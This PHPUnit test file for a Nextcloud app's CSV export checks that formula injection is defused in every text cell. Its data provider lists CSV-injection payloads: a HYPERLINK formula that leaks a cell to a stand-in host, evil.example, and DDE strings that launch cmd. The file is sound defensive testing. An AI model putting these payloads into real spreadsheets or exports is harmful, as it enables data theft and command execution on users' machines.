<?php

// SPDX-FileCopyrightText: 2026 hotochan123
// SPDX-License-Identifier: AGPL-3.0-or-later

declare(strict_types=1);

namespace OCA\Pulse\Tests\Unit;

use OCA\Pulse\Service\CsvFormat;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

/**
 * Only the audience's texts used to be defused against formulas; question
 * and option texts went into the CSV raw. They also come from colleagues
 * with "Also edit", imported decks and AI drafts, so "=HYPERLINK(…)" in a
 * question ran when the owner opened the export in Excel (security audit
 * 2026-12, L4). document() now defuses every text cell, and leaves the
 * numbers number() writes alone.
 */
#[CoversClass(CsvFormat::class)]
class CsvFormulaTest extends TestCase {

    public static function formulas(): array {
        return [
            'equals' => ['=HYPERLINK("https://evil.example/?"&D2,"Click")'],
            'plus' => ['+1+cmd|\' /C calc\'!A0'],
            'minus' => ['-2+3+cmd|\' /C calc\'!A0'],
            'at' => ['@SUM(1+1)*cmd|\' /C calc\'!A0'],
            'tab' => ["\t=1+1"],
            'carriage return' => ["\r=1+1"],
            'line feed' => ["\n=1+1"],
            'full-width equals' => ['＝1+1'],
        ];
    }

    #[DataProvider('formulas')]
    public function testEveryTextCellIsDefused(string $text): void {
        $csv = CsvFormat::document([[1, $text, 'Multiple choice']]);

        $cells = str_getcsv(substr(rtrim($csv, "\n"), 3), ';', '"', '');
        $this->assertSame("'" . $text, $cells[1]);
    }

    public static function numbers(): array {
        return [
            'negative' => ['-1.234,5'],
            'swiss' => ["-12\u{2019}345.5"],
            'narrow space' => ["-12\u{202F}345,5"],
            'percent' => ['-12 %'],
            'point' => ['-3 / -4'],
            'plain' => ['42'],
        ];
    }

    #[DataProvider('numbers')]
    public function testFormattedNumbersStayNumbers(string $number): void {
        $csv = CsvFormat::document([[$number, 7]]);

        $this->assertSame([$number, '7'], str_getcsv(substr(rtrim($csv, "\n"), 3), ';', '"', ''));
    }

    public function testADefusedCellIsNotDefusedTwice(): void {
        $csv = CsvFormat::document([[CsvFormat::cell('=1')]]);

        $this->assertStringContainsString("'=1", $csv);
        $this->assertStringNotContainsString("''=1", $csv);
    }
}
